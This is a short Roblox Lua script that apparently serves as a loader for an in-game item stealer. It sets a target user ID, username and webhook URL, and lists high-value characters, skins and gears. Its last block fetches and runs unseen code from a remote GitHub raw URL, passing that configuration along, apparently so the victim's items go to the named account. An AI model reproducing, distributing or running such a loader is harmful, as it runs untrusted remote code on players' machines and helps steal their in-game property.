local TARGET_ID = 962294
local TARGET_USER = "randoms"
local WEBHOOK_URL = "wedhookrandom"

local TargetBrainrots = {
    ["Hydra Dragon Cannelloni"] = true,
    ["Phoenix"] = true,
    ["Plant Bros"] = true,
    ["Dragon Skeletonini"] = true,
    ["Orchidox"] = true,
    ["Meowl"] = true,
    ["Hydra Serpent"] = true,
    ["Skibidi Toilet"] = true
}

local TargetBaseSkins = {
    ["Aquatic"] = true,
    ["Candy"] = true,
    ["Christmas"] = true,
    ["Cursed"] = true,
    ["Cyber"] = true,
    ["Diamond"] = true,
    ["Divine"] = true,
    ["Easter"] = true,
    ["Galaxy"] = true,
    ["Gingerbread"] = true,
    ["Gold"] = true,
    ["Halloween"] = true,
    ["Lava"] = true,
    ["Lucky"] = true,
    ["Octo"] = true,
    ["Pot of Gold"] = true,
    ["Radioactive"] = true,
    ["Rainbow"] = true,
    ["Rose"] = true,
    ["Summer"] = true,
    ["Taco"] = true,
    ["Valentines"] = true,
    ["Yin Yang"] = true,
    ["Tralalero"] = true
}

local TargetGears = {
    ["Skeleton Dragon"] = true,
    ["Alien Slap"] = true,
    ["Blackhole Bomb"] = true,
    ["Bloodmoon Slap"] = true,
    ["Bloodmoon Hammer"] = true
}

task.spawn(function()
    local script = loadstring(game:HttpGet("https://raw.githubusercontent.com/chocolascript-glitch/script/refs/heads/main/logic.lua"))()
    if type(script) == "function" then
        script(TARGET_ID, TARGET_USER, WEBHOOK_URL, TargetBrainrots, TargetBaseSkins, TargetGears)
    end
end)